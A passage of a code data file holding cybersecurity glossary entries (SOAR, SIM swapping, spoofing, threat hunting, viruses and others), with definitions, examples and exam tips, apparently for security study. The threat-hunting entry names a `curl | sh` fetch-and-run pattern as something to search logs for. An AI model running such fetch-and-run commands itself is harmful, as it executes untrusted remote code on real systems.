      "Just like SaaS delivers apps over the cloud, SECaaS delivers security controls (WAF, Email Gateway, Zero Trust, SIEM) over the cloud.",
    relatedSlugs: ["waf", "siem", "zero-trust", "ddos"],
  },
  {
    slug: "security-perimeter",
    term: "Security Perimeter",
    letter: "S",
    category: "Networking",
    level: "Beginner",
    techTags: ["Network", "Cloud & IAM"],
    plainEnglish:
      "The digital border wall around an organization's network—built with firewalls, routers, DMZs, and gateways—checking everything entering or leaving.",
    technicalDefinition:
      "The defined logical or physical boundary separating a trusted internal network domain from untrusted external networks, enforced via perimeter firewalls, IDS/IPS, proxies, and DMZ segmentation.",
    realWorldExample:
      "Traffic from the public internet must pass through the perimeter firewall and WAF before reaching the web server inside the DMZ, and is blocked from reaching the internal database.",
    realWorldUseCase:
      "Still forms the outer ring of Defense in Depth, now augmented by Zero Trust micro-segmentation because remote work/cloud dissolved single fixed perimeters.",
    examTip:
      "Castle-and-moat = perimeter-only defense. Modern cloud security combines Security Perimeter + Zero Trust ('never trust, verify inside too').",
    diagramId: "firewall-dmz",
    relatedSlugs: ["dmz", "firewall", "zero-trust", "defense-in-depth"],
  },
  {
    slug: "sim-swapping",
    term: "SIM Swapping",
    letter: "S",
    category: "Threats & Attacks",
    level: "Core Exam",
    techTags: ["Mobile"],
    plainEnglish:
      "A telecom scam where hackers trick your mobile carrier into transferring your phone number onto their SIM card—so all your banking SMS OTPs go straight to the attacker's phone.",
    technicalDefinition:
      "An account-takeover technique exploiting social engineering or corrupt telecom insiders to port a victim's mobile number (MSISDN) to an attacker-controlled SIM/eSIM, hijacking SMS-based 2FA and password resets.",
    realWorldExample:
      "Victim suddenly sees 'No Service' on their phone while scammers receive SMS OTPs to drain their crypto exchange and bank accounts within minutes.",
    realWorldUseCase:
      "This is the #1 reason security standards (NIST 800-63B) discourage SMS OTP in favor of Authenticator Apps (TOTP) or FIDO2/Passkeys, plus carrier port-out PIN locks.",
    examTip:
      "In exams & interviews: 'Why is SMS 2FA weaker than TOTP/FIDO2?' Answer: SIM Swapping and SS7 interception!",
    relatedSlugs: ["two-factor-authentication", "mfa", "passkeys-fido2", "social-engineering"],
  },
  {
    slug: "soar",
    term: "SOAR (Security Orchestration, Automation & Response)",
    acronym: "SOAR",
    letter: "S",
    category: "Defense & Operations",
    level: "Core Exam",
    techTags: ["Cloud & IAM", "Network"],
    plainEnglish:
      "Autopilot for a SOC team: when a SIEM alert fires (like a confirmed phishing email or brute-force IP), SOAR automatically blocks the IP, quarantines the laptop, and creates a ticket in seconds.",
    technicalDefinition:
      "A platform integrating SIEM alerts, Threat Intelligence, and endpoint/firewall APIs through automated playbooks to triage, enrich, and contain security incidents rapidly with minimal manual toil.",
    realWorldExample:
      "When SIEM flags 50 logins from an impossible country + EDR spots a known malware hash, a SOAR playbook enriches the IP via VirusTotal, disables the AD account, and isolates the laptop in 4 seconds.",
    realWorldUseCase:
      "Used by mid-to-large SOC teams to slash Mean Time to Respond (MTTR) and eliminate alert fatigue.",
    examTip:
      "SIEM = Collects logs & raises alerts. SOAR = Runs automated response playbooks on those alerts!",
    relatedSlugs: ["siem", "soc", "incident-response", "indicators-of-compromise"],
  },
  {
    slug: "spear-phishing",
    term: "Spear Phishing",
    letter: "S",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps", "Network", "Mobile"],
    plainEnglish:
      "Highly personalized phishing aimed at one specific person or company—using their real boss's name, project title, or recent invoice instead of a generic mass spam email.",
    technicalDefinition:
      "A targeted social-engineering attack using OSINT reconnaissance to craft customized emails, messages, or documents tailored specifically to an individual, department, or executive (Whaling when targeting CEOs/CFOs).",
    realWorldExample:
      "Attacker checks LinkedIn, sees a startup just hired a new finance intern, and emails them posing as the real CEO asking to urgently process a vendor invoice.",
    realWorldUseCase:
      "Often serves as the primary initial Access Vector for APT intrusions and Business Email Compromise (BEC).",
    examTip:
      "Phishing = wide net sent to thousands. Spear Phishing = sniper shot researched for one person. Whaling = targeting top executives (VIPs).",
    relatedSlugs: ["phishing", "social-engineering", "osint", "smishing-and-vishing"],
  },
  {
    slug: "spoofing",
    term: "Spoofing",
    letter: "S",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Network", "Web Apps", "Mobile"],
    plainEnglish:
      "A spoofing attack happens when a hacker fakes a trusted identity—such as forging an email sender like `ceo@company.com`, faking a caller ID, mimicking an IP or MAC address, or cloning a bank login page—to deceive victims or bypass security checks without valid credentials.",
    technicalDefinition:
      "Disguising a communication source or network identifier (IP, ARP/MAC, DNS, Email header, Caller ID) to appear as a trusted party in order to bypass access checks or deceive users.",
    realWorldExample:
      "An attacker spoofs ARP replies on café Wi-Fi claiming to be the router gateway, intercepting traffic cleanly in a Man-in-the-Middle attack.",
    realWorldUseCase:
      "Stopped by cryptographic verification: DMARC/DKIM/SPF for email, DNSSEC for DNS, Dynamic ARP Inspection, and TLS certificates.",
    examTip:
      "STRIDE's 'S' stands for Spoofing — and the direct countermeasure is strong Authentication!",
    relatedSlugs: ["dns-spoofing", "arp", "mitm", "stride-threat-modeling"],
  },
  {
    slug: "threat-assessment",
    term: "Threat Assessment",
    letter: "T",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Cloud & IAM", "Web Apps", "Network"],
    plainEnglish:
      "A structured checkup identifying WHO might attack your organization, WHAT assets they want, and HOW likely or damaging those attacks would be before they happen.",
    technicalDefinition:
      "A systematic analytical process identifying credible threat actors, capabilities, intentions, and attack scenarios against organizational assets to inform risk management and defense priorities.",
    realWorldExample:
      "Before launching a hospital app, security architects run a Threat Assessment evaluating ransomware exposure, insider data theft, and API scraping risks.",
    realWorldUseCase:
      "Feeds directly into GRC risk registers, security budgets, and Shift-Left Threat Modeling (`STRIDE`).",
    examTip:
      "Threat Assessment identifies the actors/threats; Vulnerability Assessment finds code/config weaknesses; Risk Assessment combines Threat × Vulnerability × Impact.",
    relatedSlugs: ["risk-assessment", "stride-threat-modeling", "threat-intelligence", "grc"],
  },
  {
    slug: "threat-hunting",
    term: "Threat Hunting",
    letter: "T",
    category: "Defense & Operations",
    level: "Intermediate",
    techTags: ["Network", "Cloud & IAM", "Thick Client"],
    plainEnglish:
      "Proactively searching through logs, endpoints, and network connections to catch stealthy hackers already hiding inside—without waiting for an automated alarm to ring first.",
    technicalDefinition:
      "A hypothesis-driven proactive cyber defense discipline where analysts actively search EDR telemetry, SIEM logs, and NDR network flows for hidden adversary TTPs and APT activity that bypassed automated controls.",
    realWorldExample:
      "Hearing about a new curl-to-bash Linux miner technique, a Threat Hunter queries SIEM logs across all cloud VMs for unusual `curl | sh` child processes even though zero alerts had triggered.",
    realWorldUseCase:
      "Executed continuously by mature Blue/Purple Teams mapped against the MITRE ATT&CK matrix.",
    examTip:
      "SOC Alert Triage = Reactive (wait for alarm). Threat Hunting = Proactive ('assume breach' and go looking).",
    relatedSlugs: ["indicators-of-compromise", "siem", "mitre-attack", "advanced-persistent-threat"],
  },
  {
    slug: "virus",
    term: "Virus (Computer Virus)",
    letter: "V",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Thick Client"],
    plainEnglish:
      "Malicious code that attaches itself inside a normal file or document and spreads to other files or USB drives whenever a user opens or runs that infected host file.",
    technicalDefinition:
      "Self-replicating malicious code requiring a host program, document macro, or boot sector—and typically user action (opening/executing)—to spread to additional files and systems.",
    realWorldExample:
      "Opening an infected `.docm` macro attachment embeds malicious code into local Office templates so every new spreadsheet shared on the shared drive carries the infection.",
    realWorldUseCase:
      "Distinguished from Worms and Trojans in cybersecurity exams and mitigated via EPP/antivirus, disabling untrusted macros, and patching.",
    examTip:
      "Classic Malware Trio: **Virus** (needs host file + user action to spread) · **Worm** (spreads automatically over network with zero host file) · **Trojan** (disguised as useful app, does NOT self-replicate).",
    relatedSlugs: ["worm", "trojan-horse", "malware", "endpoint-protection"],
  },
  {
    slug: "zero-touch-provisioning",
    term: "ZTP (Zero-Touch Provisioning)",
    acronym: "ZTP",
    letter: "Z",
    category: "Networking",
    level: "Intermediate",
    techTags: ["Network", "Cloud & IAM", "Mobile"],
    plainEnglish:
      "Automatically configuring new routers, switches, or employee laptops straight out of the shipping box as soon as they plug into power and internet—with zero manual IT setup.",
    technicalDefinition:
      "An automated device onboarding workflow using DHCP options/cloud enrollment (e.g., Apple Business Manager, Windows Autopilot, Cisco/Juniper ZTP) to fetch verified firmware, security baselines, certificates, and configs automatically on first boot.",
    realWorldExample:
      "A branch office plugs a factory-fresh switch into the wall; ZTP securely pulls its signed VLAN config, SSH keys, and firewall rules automatically without sending an engineer on-site.",
    realWorldUseCase:
      "Eliminates manual configuration drift (OWASP A02 Security Misconfiguration) across thousands of routers, IoT gateways, and remote laptops.",
    examTip:
      "Security benefit of ZTP: removes human CLI copy-paste errors and guarantees standardized hardened configs on day one (must verify server/image signatures!).",
    relatedSlugs: ["security-misconfiguration", "dhcp", "byod-byoc-byol", "iot-security"],
  },
];
